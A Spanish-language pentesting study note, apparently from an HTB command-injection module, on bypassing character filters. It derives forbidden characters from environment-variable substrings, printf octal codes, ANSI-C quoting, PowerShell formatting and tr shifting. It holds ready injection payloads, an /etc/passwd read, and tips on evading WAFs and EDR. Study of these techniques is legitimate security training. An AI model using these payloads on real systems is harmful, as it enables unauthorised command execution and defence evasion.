---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Command-Injection
Descripción: "Producir un carácter prohibido sin teclearlo: sub-cadena de variables de entorno, octal de printf y desplazamiento en ASCII con tr"
Fecha de actualización: 2026-12-11
Nota previa: "[[04 - Bypass de filtros de espacios]]"
Nota siguiente: "[[06 - Bypass de comandos en blacklist]]"
Area: "[[Command Injection.base|Command Injection]]"
---
Tras el espacio, los caracteres que más se filtran son la barra `/` y la contrabarra `\` —imprescindibles para rutas en Linux y Windows— y los propios operadores de inyección como `;`. La técnica general es la misma para todos: <mark style="background: #ADCCFFA6;">producir el carácter que necesitamos sin teclearlo</mark>, dejando que la shell lo genere por nosotros. Hay dos familias fiables: extraerlo de una variable de entorno, o desplazarlo en la tabla ASCII.

# Linux: substring de variables de entorno

A diferencia de `${IFS}` —que se expande directamente a un espacio—, no existe una variable cuyo valor sea solo `/` o `;`. Pero esos caracteres **aparecen dentro** de variables comunes, y `bash` permite recortar una variable a un único carácter con la sintaxis `${variable:offset:length}`.

El `$PATH` casi siempre empieza por `/`:

```shell-session
$ echo ${PATH}
/usr/local/bin:/usr/bin:/bin:/usr/games

$ echo ${PATH:0:1}
/
```

`${PATH:0:1}` toma desde la posición `0` un solo carácter → `/`. La barra ya es nuestra sin haberla escrito. El mismo recorte sobre otras variables produce otros caracteres; el punto y coma, por ejemplo, vive dentro de `$LS_COLORS`:

```shell-session
$ echo ${LS_COLORS:10:1}
;
```

> [!important]+ En el payload va sin `echo`
> El `echo` de los ejemplos solo sirve para **ver** el carácter en la terminal. <mark style="background: #FF5582A6;">Dentro del payload se usa la expansión a secas</mark>: la shell la sustituye antes de ejecutar el comando. Así, para inyectar un `;` y un espacio sin teclear ninguno de los dos:
> ```text
> 127.0.0.1${LS_COLORS:10:1}${IFS}
> ```

Para cazar qué variable contiene el carácter que te falta, vuelca el entorno y búscalo:

```shell-session
$ printenv      # o 'env' — lista todas las variables y sus valores
```

Localiza tu carácter en algún valor, cuenta su posición, y recórtalo con `${VAR:pos:1}`. `$HOME` y `$PWD` también empiezan por `/` y sirven igual que `$PATH`.

## Generar caracteres con `printf`

Una alternativa que HTB no menciona y conviene tener: `printf` interpreta secuencias octales, lo que produce **cualquier** byte sin teclearlo. `/` es `057` en octal, `;` es `073`:

```shell-session
$ echo $(printf '\57')
/
```

Es útil cuando ni las variables ni el shifting encajan, porque cubre todo el rango ASCII de forma sistemática.

# Windows: CMD y PowerShell

El mismo concepto funciona en Windows con su propia sintaxis de substring.

En `cmd.exe`, se recorta una variable indicando posición de inicio y un final negativo (longitud a descartar desde el final):

```cmd-session
C:\htb> echo %HOMEPATH:~6,-11%
\
```

En `PowerShell`, una cadena es un array de caracteres, así que basta el índice —sin necesidad de inicio y fin:

```powershell-session
PS C:\htb> $env:HOMEPATH[0]
\
```

`Get-ChildItem Env:` (o su alias `gci env:`) lista todas las variables de entorno para localizar la que contiene el carácter buscado.

# El método: localizar el carácter en una variable

Buscar a ojo en `printenv` funciona una vez; a la tercera conviene automatizarlo. Este bucle recorre todas las variables de entorno e imprime la expansión exacta que produce el carácter que buscas:

```bash
TARGET='/'
for v in $(compgen -v); do
  val="${!v}"
  i=0
  while [ $i -lt ${#val} ]; do
    [ "${val:$i:1}" = "$TARGET" ] && echo "\${$v:$i:1}"
    i=$((i+1))
  done
done | head -5
```

<mark style="background: #FFB8EBA6;">`compgen -v` lista los nombres de variable y `${!v}` es la **expansión indirecta**</mark> —el valor de la variable cuyo nombre está en `$v`—, que es la pieza que hace que el bucle funcione sin `eval`. La salida es directamente la expansión que puedes pegar en el payload.

Lo ejecutas en una máquina con un entorno parecido al del objetivo, no en el objetivo: las variables comunes (`PATH`, `HOME`, `PWD`, `LS_COLORS`, `IFS`) están en cualquier shell interactivo de Linux.

# La tabla de atajos

Para los caracteres que de verdad hacen falta, las expansiones más cortas y fiables:

| Carácter | Expansión | Fuente |
| - | - | - |
| `/` | `${PATH:0:1}` · `${HOME:0:1}` · `${PWD:0:1}` | Las tres empiezan por `/` |
| espacio | `${IFS}` · `$IFS$9` · `%09` | `IFS` por defecto lo contiene |
| `;` | `${LS_COLORS:10:1}` | Presente en cualquier shell con colores |
| `:` | `${PATH:5:1}` | Separador de rutas del `PATH` |
| `.` | `${HOME:1:1}` no sirve → usar `$(printf '\56')` | Depende del entorno |
| `-` | `${LS_COLORS:?}` variable → mejor `$(printf '\55')` | — |
| Cualquiera | `$(printf '\NNN')` con el octal | <mark style="background: #FF5582A6;">Cubre los 128 caracteres ASCII</mark> |

<mark style="background: #8000E1A6;">La última fila es la que conviene memorizar</mark>, porque convierte el problema de "qué variable contiene mi carácter" en una consulta a `man ascii`: es sistemática, no depende del entorno del objetivo y no requiere exploración previa.

# ANSI-C quoting: la vía que casi nadie cataloga

`bash` soporta una forma de cita que interpreta secuencias de escape de C, `$'...'`, y produce cualquier byte sin `printf` ni sub-shell:

```shell-session
$ echo $'\x2f'
/
$ echo $'\57'
/
$ cat $'\x2f'etc$'\x2f'passwd
root:x:0:0:root:/root:/bin/bash
```

<mark style="background: #FFB86CA6;">Es más corto que `$(printf ...)` y evita la sub-shell</mark>, lo que importa cuando el filtro bloquea `$(` o `` ` ``. Acepta `\xHH` (hex), `\NNN` (octal) y `\uHHHH` (Unicode), y funciona también en `zsh`. En `sh` estricto (`dash`) no, así que si falla es señal de que la shell intermedia no es `bash`, lo cual ya es información útil.

# La variante de PowerShell

En Windows, además del indexado de variables, está la construcción del carácter por su código:

```powershell-session
PS C:\htb> [char]47                       # /
PS C:\htb> [char]59                       # ;
PS C:\htb> "{0}etc{0}passwd" -f [char]47  # el operador de formato
PS C:\htb> $env:HOMEPATH[0]               # \
```

El operador `-f` es el equivalente práctico de la tabla de arriba: <mark style="background: #FFB8EBA6;">permite dejar el carácter prohibido fuera de la cadena literal</mark> y reinyectarlo al formatear, sin que aparezca nunca en el payload.

# Character shifting: desplazar en ASCII

Cuando el carácter no aparece cómodamente en ninguna variable, se puede **generar desplazándolo** desde su vecino en la tabla ASCII. `tr` traduce un rango de caracteres a otro desplazado una posición. <mark style="background: #8000E1A6;">Basta encontrar el carácter justo anterior al que queremos</mark> (con `man ascii`) y pasarlo:

```shell-session
$ man ascii     # \ está en 92; el anterior, [ , en 91
$ echo $(tr '!-}' '"-~'<<<[)
\
```

`tr '!-}' '"-~'` mapea cada carácter del rango `!`–`}` al siguiente, así que `[` (91) sale como `\` (92). En Windows se logra lo mismo con `PowerShell`, aunque las construcciones son más largas.

# Vivir de la tierra: solo lo que ofrece el sistema

Todas estas técnicas comparten una virtud que las hace valiosas más allá de este módulo: <mark style="background: #FFB86CA6;">no suben ni un solo byte al objetivo</mark>. Generan los caracteres prohibidos a partir de lo que ya existe —variables de entorno, `printf`, `tr`—, sin descargar herramientas ni escribir ficheros. Es el principio *Living off the Land* (LOTL): operar exclusivamente con los binarios y recursos nativos del sistema. Para nosotros en command injection eso tiene dos ventajas concretas: el bypass funciona aunque el objetivo no tenga salida a internet ni permisos de escritura, y deja <mark style="background: #FF5582A6;">muchos menos artefactos</mark> que un EDR pueda correlacionar. Cuanto más se apoye el payload en primitivas del propio shell, más se confunde con actividad legítima.

# Realidad frente a un WAF

| Técnica | Linux | Windows |
| - | - | - |
| Substring de variable | `${PATH:0:1}` → `/` | `%HOMEPATH:~6,-11%` / `$env:HOMEPATH[0]` |
| `printf` octal | `$(printf '\57')` → `/` | — |
| Character shifting | `$(tr '!-}' '"-~'<<<[)` → `\` | (más verboso) |

> [!warning]+ Estas firmas también son conocidas
> `${PATH:0:1}` y `${LS_COLORS:10:1}` aparecen en cualquier hoja de trucos, así que un WAF actualizado puede detectarlas. <mark style="background: #FFB86CA6;">Su fuerza real está contra blacklists caseras</mark>, que rara vez contemplan la expansión de variables. Contra un WAF, combínalas con la [[07 - Ofuscación avanzada de comandos|ofuscación]] para romper la firma estática, o busca el carácter por una vía menos catalogada (`printf`, shifting).

> [!info]+ Fuentes
> - [PayloadsAllTheThings — Bypass blacklisted characters](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md)
> - `man ascii` y `man bash` (sección *Parameter Expansion*) — la referencia local, siempre disponible en el objetivo.

Resueltos los caracteres, queda el último filtro frecuente: el que bloquea el **nombre del comando** (`whoami`, `cat`, `nc`). [[06 - Bypass de comandos en blacklist]].
